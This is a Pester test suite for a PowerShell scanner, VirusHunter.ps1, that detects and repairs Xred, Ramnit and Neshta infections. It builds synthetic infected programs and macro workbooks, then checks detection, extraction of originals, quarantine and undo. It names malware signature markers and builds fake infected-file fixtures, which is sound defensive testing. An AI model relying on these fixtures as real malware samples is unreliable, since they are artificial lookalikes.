#Requires -Version 5.1
# Tests for VirusHunter.ps1. Dot-sourcing the script loads its functions without
# running a scan. Files live in Pester's $TestDrive; registry checks run against
# an in-memory registry, so nothing on the machine running the tests is touched.

BeforeAll {
    . "$PSScriptRoot\..\VirusHunter.ps1"
    . "$PSScriptRoot\TestHelpers.ps1"

    function New-Workspace {
        # A fresh folder + a fresh session. -Fix turns repairs on.
        param([switch]$Fix)
        $dir = Join-Path $TestDrive ([Guid]::NewGuid().ToString('N'))
        $null = New-Item -ItemType Directory -Path $dir
        Reset-VirusHunterState
        Reset-ScanCounters
        $script:Quiet = $true
        $script:RegHook = $null
        $script:VerdictHook = $null
        $script:ArchiveListHook = $null
        $script:ArchiveToolSearched = $false
        $script:PreferHidden = $false
        $null = Initialize-Session -Root (Join-Path $dir '_session') -FixMode ([bool]$Fix)
        return $dir
    }
    function Get-Hash { param($Path) return (Get-FileSha256 $Path) }

    # Pester's $TestDrive sits under the user's Temp folder on Windows, and "a
    # startup program that runs from Temp" is something the scanner flags on
    # purpose. Tests that need an ordinary-looking program location use this
    # folder instead (removed again in AfterAll).
    $script:NeutralDirs = New-Object System.Collections.Generic.List[string]
    function New-NeutralDir {
        $base = $TestDrive
        if ($env:OS -eq 'Windows_NT' -and $env:ProgramData) { $base = $env:ProgramData }
        $dir = Join-Path $base ('VirusHunterTest-' + [Guid]::NewGuid().ToString('N'))
        $null = New-Item -ItemType Directory -Path (Join-Path $dir 'App')
        $script:NeutralDirs.Add($dir)
        return (Join-Path $dir 'App')
    }
    function Get-FindingCount { param($Severity) return @($script:Findings | Where-Object { $_.Severity -eq $Severity }).Count }
}

AfterAll {
    foreach ($d in $script:NeutralDirs) { Remove-Item -LiteralPath $d -Recurse -Force -ErrorAction SilentlyContinue }
}

Describe 'Get-FileVerdict' {
    BeforeAll { $dir = New-Workspace }

    It 'accepts an ordinary program' {
        $p = Join-Path $dir 'clean.exe'; New-TestOriginalProgram -Path $p
        (Get-FileVerdict -LiteralPath $p).Verdict | Should -Be 'Clean'
    }
    It 'recognises an Xred wrapper and locates the embedded original' {
        $o = Join-Path $dir 'o1.exe'; $i = Join-Path $dir 'i1.exe'
        New-TestOriginalProgram -Path $o
        New-TestXredWrapper -Path $i -OriginalPath $o
        $v = Get-FileVerdict -LiteralPath $i
        $v.Verdict | Should -Be 'XredInfected'
        $v.PayloadSize | Should -Be (Get-Item $o).Length
    }
    It 'recognises a 64-bit wrapper' {
        $o = Join-Path $dir 'o64.exe'; $i = Join-Path $dir 'i64.exe'
        New-TestPE -Path $o -Is64
        New-TestXredWrapper -Path $i -OriginalPath $o -Is64
        (Get-FileVerdict -LiteralPath $o).Verdict | Should -Be 'Clean'
        (Get-FileVerdict -LiteralPath $i).Verdict | Should -Be 'XredInfected'
    }
    It 'recognises the worm body (version marker + workbook template, no original)' {
        $p = Join-Path $dir 'body.exe'; New-TestXredBody -Path $p
        (Get-FileVerdict -LiteralPath $p).Verdict | Should -Be 'XredBody'
    }
    It 'recognises the worm body by its version text alone' {
        $rc = New-Object System.Collections.Specialized.OrderedDictionary
        $rc['EXEVSNX'] = [byte[]](49, 48, 54)
        $p = Join-Path $dir 'body2.exe'
        New-TestPE -Path $p -RcData $rc -VersionText 'Synaptics Pointing Device Driver'
        (Get-FileVerdict -LiteralPath $p).Verdict | Should -Be 'XredBody'
    }
    It 'only suspects a file that has the version marker and nothing else' {
        $rc = New-Object System.Collections.Specialized.OrderedDictionary
        $rc['EXEVSNX'] = [byte[]](49, 48, 54)
        $p = Join-Path $dir 'suspect.exe'
        New-TestPE -Path $p -RcData $rc
        (Get-FileVerdict -LiteralPath $p).Verdict | Should -Be 'XredSuspect'
    }
    It 'recognises a wrapper that has the embedded original but not the version marker' {
        $o = Join-Path $dir 'ov.exe'; New-TestOriginalProgram -Path $o -Seed 31
        $rc = New-Object System.Collections.Specialized.OrderedDictionary
        $rc['EXERESX'] = [System.IO.File]::ReadAllBytes($o)
        $p = Join-Path $dir 'packed-variant.exe'
        New-TestPE -Path $p -RcData $rc
        $v = Get-FileVerdict -LiteralPath $p
        $v.Verdict | Should -Be 'XredInfected'
        $out = Join-Path $dir 'packed-variant.out'
        (Export-XredOriginal -LiteralPath $p -Destination $out).Success | Should -BeTrue
        (Get-Hash $out) | Should -Be (Get-Hash $o)
    }
    It 'only suspects an EXERESX resource that does not hold a program' {
        $rc = New-Object System.Collections.Specialized.OrderedDictionary
        $rc['EXERESX'] = (New-Object byte[] 300)
        $p = Join-Path $dir 'odd.exe'
        New-TestPE -Path $p -RcData $rc
        (Get-FileVerdict -LiteralPath $p).Verdict | Should -Be 'XredSuspect'
    }
    It 'does not mistake the synaptics-recover decoy for an infection' {
        $rc = New-Object System.Collections.Specialized.OrderedDictionary
        $rc['EXEVSNX'] = [byte[]](1); $rc['EXERESX'] = [byte[]](1, 2, 3); $rc['XLSM'] = [byte[]](1); $rc['_114514'] = [byte[]](1)
        $p = Join-Path $dir 'decoy.exe'
        New-TestPE -Path $p -RcData $rc
        (Get-FileVerdict -LiteralPath $p).Verdict | Should -Be 'XredDecoy'
    }
    It 'reports a wrapper whose embedded original is not a program' {
        $rc = New-Object System.Collections.Specialized.OrderedDictionary
        $rc['EXEVSNX'] = [byte[]](1); $rc['EXERESX'] = (New-Object byte[] 500)
        $p = Join-Path $dir 'broken.exe'
        New-TestPE -Path $p -RcData $rc
        (Get-FileVerdict -LiteralPath $p).Verdict | Should -Be 'XredInfectedDamaged'
    }
    It 'reports a wrapper that was cut off in the middle of the original' {
        $o = Join-Path $dir 'o2.exe'; $i = Join-Path $dir 'i2.exe'; $cut = Join-Path $dir 'i2cut.exe'
        New-TestOriginalProgram -Path $o -OverlaySize 40000
        New-TestXredWrapper -Path $i -OriginalPath $o
        $bytes = [System.IO.File]::ReadAllBytes($i)
        [System.IO.File]::WriteAllBytes($cut, [byte[]]$bytes[0..20000])
        (Get-FileVerdict -LiteralPath $cut).Verdict | Should -Be 'XredInfectedDamaged'
    }
    It 'detects a Ramnit section' {
        $p = Join-Path $dir 'ramnit.exe'; New-TestPE -Path $p -ExtraSections @('.rmnet')
        (Get-FileVerdict -LiteralPath $p).Verdict | Should -Be 'RamnitInfected'
    }
    It 'detects a Neshta-infected program and the bare virus body' {
        $inf = Join-Path $dir 'neshta-inf.exe'; $body = Join-Path $dir 'neshta-body.exe'
        New-TestNeshtaFile -Path $inf
        New-TestNeshtaFile -Path $body -BodyOnly
        (Get-Item $body).Length | Should -Be 41472
        (Get-FileVerdict -LiteralPath $inf).Verdict | Should -Be 'NeshtaInfected'
        (Get-FileVerdict -LiteralPath $body).Verdict | Should -Be 'NeshtaBody'
    }
    It 'does not call an old Delphi-style program Neshta without the marker text' {
        $p = Join-Path $dir 'delphi.exe'
        New-TestPE -Path $p -CodeBytes (New-Object byte[] 50000) -ExtraSections @('DATA', 'BSS')
        (Get-FileVerdict -LiteralPath $p).Verdict | Should -Be 'Clean'
    }
    It 'reports damaged files with a reason' {
        $o = Join-Path $dir 'o3.exe'; New-TestOriginalProgram -Path $o -OverlaySize 100
        $bytes = [System.IO.File]::ReadAllBytes($o)
        $trunc = Join-Path $dir 'trunc.exe'; [System.IO.File]::WriteAllBytes($trunc, [byte[]]$bytes[0..899])
        $zero = Join-Path $dir 'zero.exe'; [System.IO.File]::WriteAllBytes($zero, (New-Object byte[] 4096))
        $empty = Join-Path $dir 'empty.exe'; [System.IO.File]::WriteAllBytes($empty, (New-Object byte[] 0))
        $html = Join-Path $dir 'html.exe'; [System.IO.File]::WriteAllText($html, ('<html>' + ('x' * 200) + '</html>'))
        (Get-FileVerdict -LiteralPath $trunc).Verdict | Should -Be 'Truncated'
        $v = Get-FileVerdict -LiteralPath $zero; $v.Verdict | Should -Be 'NotPE'; $v.Detail | Should -Match 'zeros'
        $v = Get-FileVerdict -LiteralPath $empty; $v.Verdict | Should -Be 'NotPE'; $v.Detail | Should -Match 'empty'
        $v = Get-FileVerdict -LiteralPath $html; $v.Verdict | Should -Be 'NotPE'; $v.PE.Legacy | Should -BeFalse
    }
    It 'treats an old DOS program as legacy, not damaged' {
        $p = Join-Path $dir 'dos.exe'
        $bytes = New-Object byte[] 300; $bytes[0] = 0x4D; $bytes[1] = 0x5A
        [System.IO.File]::WriteAllBytes($p, $bytes)
        $v = Get-FileVerdict -LiteralPath $p
        $v.Verdict | Should -Be 'NotPE'
        $v.PE.Legacy | Should -BeTrue
    }
    It 'returns Unreadable for a file that does not exist' {
        (Get-FileVerdict -LiteralPath (Join-Path $dir 'nope.exe')).Verdict | Should -Be 'Unreadable'
    }
}

Describe 'Export-XredOriginal' {
    BeforeAll { $dir = New-Workspace }

    It 'extracts the original byte-for-byte and leaves the source alone' {
        $o = Join-Path $dir 'o.exe'; $i = Join-Path $dir 'i.exe'; $out = Join-Path $dir 'out.exe'
        New-TestOriginalProgram -Path $o -OverlaySize 300000
        New-TestXredWrapper -Path $i -OriginalPath $o
        $before = Get-Hash $i
        $r = Export-XredOriginal -LiteralPath $i -Destination $out
        $r.Success | Should -BeTrue
        $r.Levels | Should -Be 1
        (Get-Hash $out) | Should -Be (Get-Hash $o)
        (Get-Hash $i) | Should -Be $before
    }
    It 'unwraps a wrapper inside a wrapper' {
        $o = Join-Path $dir 'o2.exe'; $i1 = Join-Path $dir 'i2a.exe'; $i2 = Join-Path $dir 'i2b.exe'; $out = Join-Path $dir 'out2.exe'
        New-TestOriginalProgram -Path $o -Seed 5
        New-TestXredWrapper -Path $i1 -OriginalPath $o
        New-TestXredWrapper -Path $i2 -OriginalPath $i1
        $r = Export-XredOriginal -LiteralPath $i2 -Destination $out
        $r.Success | Should -BeTrue
        $r.Levels | Should -Be 2
        (Get-Hash $out) | Should -Be (Get-Hash $o)
    }
    It 'refuses files that are not wrappers and leaves nothing behind' {
        $o = Join-Path $dir 'o3.exe'; $body = Join-Path $dir 'b3.exe'
        New-TestOriginalProgram -Path $o; New-TestXredBody -Path $body
        foreach ($src in @($o, $body)) {
            $out = "$src.out"
            (Export-XredOriginal -LiteralPath $src -Destination $out).Success | Should -BeFalse
            Test-Path $out | Should -BeFalse
        }
        @(Get-ChildItem $dir -Filter '*.vh*').Count | Should -Be 0
    }
}

Describe 'Excel workbooks' {
    BeforeAll { $dir = New-Workspace }

    It 'flags a workbook whose macro contains the Xred download address' {
        $p = Join-Path $dir 'bad.xlsm'; New-TestWorkbook -Path $p -Infected
        (Test-XredWorkbook -LiteralPath $p).Infected | Should -BeTrue
    }
    It 'does not flag a workbook with an unrelated macro, or with no macro' {
        $p = Join-Path $dir 'ok.xlsm'; New-TestWorkbook -Path $p
        $q = Join-Path $dir 'plain.xlsm'; New-TestWorkbook -Path $q -NoMacro
        (Test-XredWorkbook -LiteralPath $p).Infected | Should -BeFalse
        (Test-XredWorkbook -LiteralPath $q).Infected | Should -BeFalse
    }
    It 'does not flag a file that is not a workbook at all' {
        $p = Join-Path $dir 'junk.xlsm'; [System.IO.File]::WriteAllText($p, 'not a zip')
        (Test-XredWorkbook -LiteralPath $p).Infected | Should -BeFalse
    }
    It 'rebuilds the workbook without the macro and un-hides the sheets' {
        $p = Join-Path $dir 'fix.xlsm'; $out = Join-Path $dir 'fix.xlsx'
        New-TestWorkbook -Path $p -Infected
        $before = Get-Hash $p
        (Repair-XredWorkbook -LiteralPath $p -Destination $out).Success | Should -BeTrue
        (Get-Hash $p) | Should -Be $before
        $parts = Get-TestZipText $out
        $parts.Keys | Should -Not -Contain 'xl/vbaProject.bin'
        $parts['[Content_Types].xml'] | Should -Not -Match 'vbaProject'
        $parts['[Content_Types].xml'] | Should -Not -Match 'macroEnabled'
        $parts['[Content_Types].xml'] | Should -Match 'spreadsheetml\.sheet\.main\+xml'
        $parts['xl/_rels/workbook.xml.rels'] | Should -Not -Match 'vbaProject'
        $parts['xl/_rels/workbook.xml.rels'] | Should -Match 'sheet1\.xml'
        $parts['xl/workbook.xml'] | Should -Not -Match 'state='
        $parts['xl/workbook.xml'] | Should -Match 'name="Data"'
        $parts['xl/worksheets/sheet1.xml'] | Should -Match '4242'
        # Every rewritten part must still be well-formed XML with no BOM.
        foreach ($name in '[Content_Types].xml', 'xl/_rels/workbook.xml.rels', 'xl/workbook.xml') {
            { [xml]$parts[$name] } | Should -Not -Throw
            [int][char]$parts[$name][0] | Should -Be 60
        }
        (Test-XredWorkbook -LiteralPath $out).Infected | Should -BeFalse
    }
}

Describe 'Quarantine and undo' {
    It 'only reports in scan mode' {
        $dir = New-Workspace
        $p = Join-Path $dir 'a.exe'; New-TestXredBody -Path $p
        Move-ToQuarantine -LiteralPath $p -Reason 'test' | Should -BeFalse
        Test-Path $p | Should -BeTrue
        Test-Path $script:Session.ManifestPath | Should -BeFalse
    }
    It 'stores an unreadable (encrypted) copy and can put the file back exactly' {
        $dir = New-Workspace -Fix
        $p = Join-Path $dir 'a.exe'; New-TestXredBody -Path $p
        $hash = Get-Hash $p
        Move-ToQuarantine -LiteralPath $p -Reason 'test' | Should -BeTrue
        Test-Path $p | Should -BeFalse
        $stored = @(Get-ChildItem $script:Session.QuarantineDir -Filter '*.vhq')
        $stored.Count | Should -Be 1
        $raw = [System.IO.File]::ReadAllBytes($stored[0].FullName)
        ($raw[0] -eq 0x4D -and $raw[1] -eq 0x5A) | Should -BeFalse
        $script:Latin1.GetString($raw) | Should -Not -Match 'EXEVSNX'
        $manifest = Get-Content $script:Session.ManifestPath -Raw | ConvertFrom-Json
        @($manifest.Entries).Count | Should -Be 1
        @($manifest.Entries)[0].OriginalPath | Should -Be $p

        $sessionDir = $script:Session.Dir
        Invoke-Undo -SessionDir $sessionDir
        Test-Path $p | Should -BeTrue
        (Get-Hash $p) | Should -Be $hash
    }
    It 'keeps whatever is at the original path when undoing' {
        $dir = New-Workspace -Fix
        $p = Join-Path $dir 'a.exe'; New-TestXredBody -Path $p
        $null = Move-ToQuarantine -LiteralPath $p -Reason 'test'
        New-TestOriginalProgram -Path $p
        $current = Get-Hash $p
        Invoke-Undo -SessionDir $script:Session.Dir
        (Get-Hash "$p.vh-replaced") | Should -Be $current
        (Get-FileVerdict -LiteralPath $p).Verdict | Should -Be 'XredBody'
    }
}

Describe 'Invoke-FileScan' {
    BeforeAll {
        function New-InfectedTree {
            param($Root)
            $t = @{}
            $apps = Join-Path $Root 'apps'; $docs = Join-Path $Root 'docs'; $deep = Join-Path $apps 'deep'
            $null = New-Item -ItemType Directory -Path $apps, $docs, $deep
            # 1. infected program that also has its hidden twin
            $t.Orig1 = Join-Path $Root 'orig1.bin'; New-TestOriginalProgram -Path $t.Orig1 -Seed 11
            $t.App1 = Join-Path $apps 'tool.exe'; New-TestXredWrapper -Path $t.App1 -OriginalPath $t.Orig1
            $t.Cache1 = Join-Path $apps '._cache_tool.exe'; Copy-Item $t.Orig1 $t.Cache1
            # 2. infected program with no twin (never run since it was infected)
            $t.Orig2 = Join-Path $Root 'orig2.bin'; New-TestOriginalProgram -Path $t.Orig2 -Seed 12
            $t.App2 = Join-Path $deep 'setup.exe'; New-TestXredWrapper -Path $t.App2 -OriginalPath $t.Orig2
            # 3. only the hidden twin is left (antivirus deleted the wrapper)
            $t.Orig3 = Join-Path $Root 'orig3.bin'; New-TestOriginalProgram -Path $t.Orig3 -Seed 13
            $t.App3 = Join-Path $apps 'gone.exe'
            $t.Cache3 = Join-Path $apps '._cache_gone.exe'; Copy-Item $t.Orig3 $t.Cache3
            # 4. wiped program with a good hidden twin
            $t.Orig4 = Join-Path $Root 'orig4.bin'; New-TestOriginalProgram -Path $t.Orig4 -Seed 14
            $t.App4 = Join-Path $apps 'wiped.exe'; [System.IO.File]::WriteAllBytes($t.App4, (New-Object byte[] 2048))
            $t.Cache4 = Join-Path $apps '._cache_wiped.exe'; Copy-Item $t.Orig4 $t.Cache4
            # 5. the worm itself, its workbook dropper, its own cache
            $t.Worm = Join-Path $docs 'Synaptics.exe'; New-TestXredBody -Path $t.Worm
            $t.Dropper = Join-Path $docs '~$cache1'; New-TestXredBody -Path $t.Dropper
            $t.WormCache = Join-Path $docs '._cache_Synaptics.exe'; New-TestOriginalProgram -Path $t.WormCache -Seed 15
            # 6. infected workbook, a clean one, and an existing .xlsx of the same name
            $t.Book = Join-Path $docs 'budget.xlsm'; New-TestWorkbook -Path $t.Book -Infected
            $t.CleanBook = Join-Path $docs 'macros.xlsm'; New-TestWorkbook -Path $t.CleanBook
            $t.Book2 = Join-Path $docs 'plan.xlsm'; New-TestWorkbook -Path $t.Book2 -Infected
            $t.Book2Existing = Join-Path $docs 'plan.xlsx'; [System.IO.File]::WriteAllText($t.Book2Existing, 'existing file')
            # 7. things that must be left exactly as they are
            $t.Clean = Join-Path $apps 'clean.exe'; New-TestOriginalProgram -Path $t.Clean -Seed 16
            $t.Damaged = Join-Path $apps 'damaged.exe'; [System.IO.File]::WriteAllBytes($t.Damaged, (New-Object byte[] 0))
            $t.Neshta = Join-Path $apps 'old.exe'; New-TestNeshtaFile -Path $t.Neshta
            $t.Text = Join-Path $docs 'notes.txt'; [System.IO.File]::WriteAllText($t.Text, 'hello')
            # 8. a folder the scan is told to skip
            $skip = Join-Path $Root 'skipme'; $null = New-Item -ItemType Directory -Path $skip
            $t.SkipDir = $skip
            $t.Skipped = Join-Path $skip 'inside.exe'; New-TestXredWrapper -Path $t.Skipped -OriginalPath $t.Orig1
            return $t
        }
    }

    Context 'scan only' {
        BeforeAll {
            $root = New-Workspace
            $tree = New-InfectedTree $root
            $snapshot = @{}
            Get-ChildItem $root -Recurse -File -Force | Where-Object { $_.FullName -notlike '*_session*' } | ForEach-Object { $snapshot[$_.FullName] = Get-Hash $_.FullName }
            Invoke-FileScan -Roots @($root) -SkipDirectories @($tree.SkipDir, $script:Session.Root)
        }
        It 'changes nothing on disk' {
            $now = @{}
            Get-ChildItem $root -Recurse -File -Force | Where-Object { $_.FullName -notlike '*_session*' } | ForEach-Object { $now[$_.FullName] = Get-Hash $_.FullName }
            $now.Count | Should -Be $snapshot.Count
            foreach ($k in $snapshot.Keys) { $now[$k] | Should -Be $snapshot[$k] }
            $script:Stats.FIXED | Should -Be 0
        }
        It 'finds each infected, missing and damaged item' {
            $items = @($script:Findings | ForEach-Object { $_.Item })
            $items | Should -Contain $tree.App1
            $items | Should -Contain $tree.App2
            $items | Should -Contain $tree.App3
            $items | Should -Contain $tree.App4
            $items | Should -Contain $tree.Worm
            $items | Should -Contain $tree.Dropper
            $items | Should -Contain $tree.WormCache
            $items | Should -Contain $tree.Book
            $items | Should -Contain $tree.Damaged
            $items | Should -Contain $tree.Neshta
        }
        It 'does not flag clean files or the skipped folder' {
            $items = @($script:Findings | ForEach-Object { $_.Item })
            $items | Should -Not -Contain $tree.Clean
            $items | Should -Not -Contain $tree.CleanBook
            $items | Should -Not -Contain $tree.Skipped
        }
        It 'says what it would do' { $script:Stats.WOULD | Should -BeGreaterThan 5 }
    }

    Context 'with -Fix' {
        BeforeAll {
            $root = New-Workspace -Fix
            $tree = New-InfectedTree $root
            $keep = @{}
            foreach ($k in 'Clean', 'CleanBook', 'Damaged', 'Neshta', 'Text', 'Skipped', 'Book2Existing') { $keep[$k] = Get-Hash $tree[$k] }
            $infectedHash = Get-Hash $tree.App1
            Invoke-FileScan -Roots @($root) -SkipDirectories @($tree.SkipDir, $script:Session.Root)
            Save-SessionFiles
        }
        It 'restores an infected program and removes its redundant hidden twin' {
            (Get-Hash $tree.App1) | Should -Be (Get-Hash $tree.Orig1)
            Test-Path $tree.Cache1 | Should -BeFalse
        }
        It 'restores an infected program that has no hidden twin' {
            (Get-Hash $tree.App2) | Should -Be (Get-Hash $tree.Orig2)
        }
        It 'brings back a program whose wrapper was deleted, from the hidden twin' {
            (Get-Hash $tree.App3) | Should -Be (Get-Hash $tree.Orig3)
            Test-Path $tree.Cache3 | Should -BeFalse
        }
        It 'replaces a wiped program with its hidden twin' {
            (Get-Hash $tree.App4) | Should -Be (Get-Hash $tree.Orig4)
            Test-Path $tree.Cache4 | Should -BeFalse
        }
        It 'removes the worm, its dropper and its working copy' {
            Test-Path $tree.Worm | Should -BeFalse
            Test-Path -LiteralPath $tree.Dropper | Should -BeFalse
            Test-Path $tree.WormCache | Should -BeFalse
        }
        It 'replaces an infected workbook with a clean .xlsx' {
            Test-Path $tree.Book | Should -BeFalse
            $clean = Join-Path (Split-Path $tree.Book) 'budget.xlsx'
            Test-Path $clean | Should -BeTrue
            (Get-TestZipText $clean).Keys | Should -Not -Contain 'xl/vbaProject.bin'
        }
        It 'never overwrites an existing .xlsx' {
            (Get-Hash $tree.Book2Existing) | Should -Be $keep.Book2Existing
            Test-Path (Join-Path (Split-Path $tree.Book2) 'plan (recovered).xlsx') | Should -BeTrue
            Test-Path $tree.Book2 | Should -BeFalse
        }
        It 'leaves clean, damaged, Neshta-infected and skipped files untouched' {
            foreach ($k in 'Clean', 'CleanBook', 'Damaged', 'Neshta', 'Text', 'Skipped') { (Get-Hash $tree[$k]) | Should -Be $keep[$k] }
        }
        It 'leaves no temporary files behind' {
            @(Get-ChildItem $root -Recurse -Force -File | Where-Object { $_.Name -match '\.vh(new|\d)' }).Count | Should -Be 0
        }
        It 'reports no errors and counts the repairs' {
            $script:Stats.ERROR | Should -Be 0
            $script:Scan.Repaired | Should -Be 2
            $script:Scan.RestoredFromCache | Should -Be 2
            $script:Scan.WorkbooksRepaired | Should -Be 2
        }
        It 'writes a log, a report and a manifest' {
            Test-Path $script:Session.LogPath | Should -BeTrue
            (Get-Content $script:Session.ReportPath -Raw | ConvertFrom-Json).Findings.Count | Should -BeGreaterThan 5
            Test-Path $script:Session.ManifestPath | Should -BeTrue
        }
        It 'finds nothing left to repair on a second pass' {
            $sessionRoot = $script:Session.Root
            Reset-VirusHunterState; Reset-ScanCounters; $script:Quiet = $true
            $null = Initialize-Session -Root $sessionRoot -FixMode $true -Name 'second'
            Invoke-FileScan -Roots @($root) -SkipDirectories @($tree.SkipDir, $sessionRoot)
            @($script:Findings | Where-Object { $_.Category -like 'Xred*' }).Count | Should -Be 0
            $script:Scan.Repaired | Should -Be 0
        }
        It 'can undo the whole run' {
            $sessionRoot = Join-Path $root '_session'
            $first = @(Get-ChildItem $sessionRoot -Directory | Where-Object { $_.Name -ne 'second' })[0].FullName
            Reset-VirusHunterState; $script:Quiet = $true
            Invoke-Undo -SessionDir $first
            (Get-Hash $tree.App1) | Should -Be $infectedHash
            (Get-FileVerdict -LiteralPath $tree.App2).Verdict | Should -Be 'XredInfected'
            Test-Path $tree.Worm | Should -BeTrue
            Test-Path $tree.Book | Should -BeTrue
            Test-Path $tree.Cache3 | Should -BeTrue
            (Get-Hash "$($tree.App1).vh-replaced") | Should -Be (Get-Hash $tree.Orig1)
        }
    }

    Context 'a program the antivirus will not let us read, with its hidden original beside it' {
        BeforeEach {
            $fix = $true
        }
        AfterEach { $script:VerdictHook = $null }
        It 'puts the hidden original back and removes the blocked file' {
            $root = New-Workspace -Fix
            $orig = Join-Path $root 'orig.bin'; New-TestOriginalProgram -Path $orig -Seed 21
            $program = Join-Path $root 'app.exe'; New-TestXredWrapper -Path $program -OriginalPath $orig
            $cache = Join-Path $root '._cache_app.exe'; Copy-Item $orig $cache
            $blocked = $program
            $script:VerdictHook = { param($p) if ($p -eq $blocked) { 'AntivirusBlocked' } }.GetNewClosure()
            Invoke-FileScan -Roots @($root) -SkipDirectories @($script:Session.Root)
            (Get-Hash $program) | Should -Be (Get-Hash $orig)
            Test-Path $cache | Should -BeFalse
            $script:Stats.ERROR | Should -Be 0
            $script:Scan.RestoredFromCache | Should -Be 1
            $script:AvBlocked | Should -Be 0
            @($script:Findings | Where-Object { $_.Category -eq 'Blocked program has a hidden good copy' }).Count | Should -Be 1
        }
        It 'only reports it in scan mode' {
            $root = New-Workspace
            $orig = Join-Path $root 'orig.bin'; New-TestOriginalProgram -Path $orig -Seed 22
            $program = Join-Path $root 'app.exe'; New-TestXredWrapper -Path $program -OriginalPath $orig
            $cache = Join-Path $root '._cache_app.exe'; Copy-Item $orig $cache
            $before = Get-Hash $program
            $blocked = $program
            $script:VerdictHook = { param($p) if ($p -eq $blocked) { 'AntivirusBlocked' } }.GetNewClosure()
            Invoke-FileScan -Roots @($root) -SkipDirectories @($script:Session.Root)
            $script:VerdictHook = $null
            (Get-Hash $program) | Should -Be $before
            Test-Path $cache | Should -BeTrue
            @($script:Findings | Where-Object { $_.Category -eq 'Blocked program has a hidden good copy' }).Count | Should -Be 1
            @($script:LogLines | Where-Object { $_ -match 'Would restore' }).Count | Should -Be 1
        }
        It 'leaves a blocked program alone when there is no hidden original' {
            $root = New-Workspace -Fix
            $orig = Join-Path $root 'orig.bin'; New-TestOriginalProgram -Path $orig -Seed 23
            $program = Join-Path $root 'app.exe'; New-TestXredWrapper -Path $program -OriginalPath $orig
            $before = Get-Hash $program
            $blocked = $program
            $script:VerdictHook = { param($p) if ($p -eq $blocked) { 'AntivirusBlocked' } }.GetNewClosure()
            Invoke-FileScan -Roots @($root) -SkipDirectories @($script:Session.Root)
            $script:VerdictHook = $null
            (Get-Hash $program) | Should -Be $before
            $script:AvBlocked | Should -Be 1
            @($script:Findings | Where-Object { $_.Category -eq 'Blocked by antivirus' }).Count | Should -Be 1
        }
    }

    It 'recognises the Windows "file contains a virus" error codes' {
        Test-IsAntivirusBlock (New-Object System.IO.IOException('blocked', -2147024671)) | Should -BeTrue
        Test-IsAntivirusBlock (New-Object System.IO.IOException('deleted', -2147024670)) | Should -BeTrue
        Test-IsAntivirusBlock (New-Object System.IO.IOException('sharing violation', -2147024864)) | Should -BeFalse
        Test-IsAntivirusBlock (New-Object System.UnauthorizedAccessException('denied')) | Should -BeFalse
    }

    Context 'a wrapper of a kind the markers do not identify' {
        BeforeAll {
            function New-UnmarkedWrapper {
                # An ordinary-looking program that happens to carry a full copy
                # of another file inside it, with no Xred resource markers.
                param([string]$Path, [string]$InnerPath, [int]$Lead = 7000, [int]$Tail = 900)
                $inner = [System.IO.File]::ReadAllBytes($InnerPath)
                $rand = New-Object System.Random(99)
                $before = New-Object byte[] $Lead; $rand.NextBytes($before)
                $after = New-Object byte[] $Tail; $rand.NextBytes($after)
                $overlay = New-Object byte[] ($before.Length + $inner.Length + $after.Length)
                [Array]::Copy($before, 0, $overlay, 0, $before.Length)
                [Array]::Copy($inner, 0, $overlay, $before.Length, $inner.Length)
                [Array]::Copy($after, 0, $overlay, $before.Length + $inner.Length, $after.Length)
                New-TestPE -Path $Path -Overlay $overlay
            }
        }
        It 'finds a complete copy of one file inside another, wherever it sits' {
            $dir = New-Workspace
            $inner = Join-Path $dir 'inner.bin'; New-TestOriginalProgram -Path $inner -Seed 41 -OverlaySize 30000
            $outer = Join-Path $dir 'outer.bin'; New-UnmarkedWrapper -Path $outer -InnerPath $inner
            $expected = 0x400 + 0x200 + 7000
            Find-EmbeddedCopy -ContainerPath $outer -InnerPath $inner | Should -Be $expected
            # tiny chunks force the copy to straddle many chunk boundaries
            foreach ($chunk in 600, 1024, 4096, 7001) { Find-EmbeddedCopy -ContainerPath $outer -InnerPath $inner -ChunkSize $chunk | Should -Be $expected }
        }
        It 'does not report a copy that is incomplete or altered' {
            $dir = New-Workspace
            $inner = Join-Path $dir 'inner.bin'; New-TestOriginalProgram -Path $inner -Seed 42 -OverlaySize 30000
            $outer = Join-Path $dir 'outer.bin'; New-UnmarkedWrapper -Path $outer -InnerPath $inner
            $bytes = [System.IO.File]::ReadAllBytes($outer)
            $changed = Join-Path $dir 'changed.bin'; $copy = [byte[]]$bytes.Clone(); $copy[0x600 + 7000 + 20000] = [byte]($copy[0x600 + 7000 + 20000] -bxor 0xFF)
            [System.IO.File]::WriteAllBytes($changed, $copy)
            $cut = Join-Path $dir 'cut.bin'; [System.IO.File]::WriteAllBytes($cut, [byte[]]$bytes[0..($bytes.Length - 2000)])
            Find-EmbeddedCopy -ContainerPath $changed -InnerPath $inner | Should -Be -1
            Find-EmbeddedCopy -ContainerPath $cut -InnerPath $inner | Should -Be -1
            Find-EmbeddedCopy -ContainerPath $inner -InnerPath $inner | Should -Be -1
            Find-EmbeddedCopy -ContainerPath $inner -InnerPath $outer | Should -Be -1
            Find-EmbeddedCopy -ContainerPath (Join-Path $dir 'missing.bin') -InnerPath $inner | Should -Be -1
        }
        It 'replaces the wrapper with the hidden original when -Fix is on' {
            $root = New-Workspace -Fix
            $orig = Join-Path $root 'orig.bin'; New-TestOriginalProgram -Path $orig -Seed 43 -OverlaySize 20000
            $cache = Join-Path $root '._cache_Program.exe'; Copy-Item $orig $cache
            $program = Join-Path $root 'Program.exe'; New-UnmarkedWrapper -Path $program -InnerPath $orig
            $wrapperHash = Get-Hash $program
            (Get-FileVerdict -LiteralPath $program).Verdict | Should -Be 'Clean'
            Invoke-FileScan -Roots @($root) -SkipDirectories @($script:Session.Root)
            (Get-Hash $program) | Should -Be (Get-Hash $orig)
            Test-Path $cache | Should -BeFalse
            $script:Stats.ERROR | Should -Be 0
            @($script:Findings | Where-Object { $_.Category -like 'Infected program (wrapper*' }).Count | Should -Be 1
            # and the wrapper is in quarantine, recoverable
            Invoke-Undo -SessionDir $script:Session.Dir
            (Get-Hash $program) | Should -Be $wrapperHash
        }
        It 'only reports it in scan mode' {
            $root = New-Workspace
            $orig = Join-Path $root 'orig.bin'; New-TestOriginalProgram -Path $orig -Seed 44 -OverlaySize 20000
            $cache = Join-Path $root '._cache_Program.exe'; Copy-Item $orig $cache
            $program = Join-Path $root 'Program.exe'; New-UnmarkedWrapper -Path $program -InnerPath $orig
            $before = Get-Hash $program
            Invoke-FileScan -Roots @($root) -SkipDirectories @($script:Session.Root)
            (Get-Hash $program) | Should -Be $before
            Test-Path $cache | Should -BeTrue
